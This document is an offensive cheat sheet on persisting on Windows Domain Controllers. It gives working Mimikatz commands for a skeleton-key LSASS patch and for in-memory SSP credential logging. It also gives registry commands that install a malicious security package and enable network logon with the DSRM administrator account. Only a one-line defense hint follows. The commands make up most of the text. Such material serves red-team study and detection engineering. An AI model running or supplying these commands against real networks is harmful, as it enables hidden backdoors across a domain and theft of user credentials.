# LSASS & DC Persistence

Host-level persistence mechanisms deployed directly on a Domain Controller (requires Domain Admin / `SYSTEM`).

---

## 1. Skeleton Key (In-Memory)

Patches LSASS in memory on a DC so any domain account can also authenticate using Mimikatz's default master password (`mimikatz`), while real user passwords continue working. **Cleared on reboot.**

```text
# On DC as DA / SYSTEM
mimikatz # privilege::debug
mimikatz # misc::skeleton
```

---

## 2. Custom Security Support Provider (SSP)

Records credentials submitted during local and domain logons (`C:\Windows\System32\kiwissp.log`).

```text
# In-memory injection (no reboot required)
mimikatz # privilege::debug
mimikatz # misc::memssp
```
```cmd
:: Persistent registry method (requires reboot & mimilib.dll)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0kiwissp" /f
copy mimilib.dll C:\Windows\System32\kiwissp.dll
```

---

## 3. DSRM Admin (`DsrmAdminLogonBehavior`)

Directory Services Restore Mode (DSRM) is a local Administrator account on every DC. Setting `DsrmAdminLogonBehavior` to `2` allows network authentication with the DSRM account's NT hash even when AD is running normally.

```cmd
# Allow remote/network logon using DSRM account (Behavior = 2)
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f

# Reset DSRM password via ntdsutil
ntdsutil "set dsrm password" "reset password on server null" q q
```

**Defense:** Audit `Security Packages`, `DsrmAdminLogonBehavior`, and LSASS process integrity / Credential Guard / PPL.

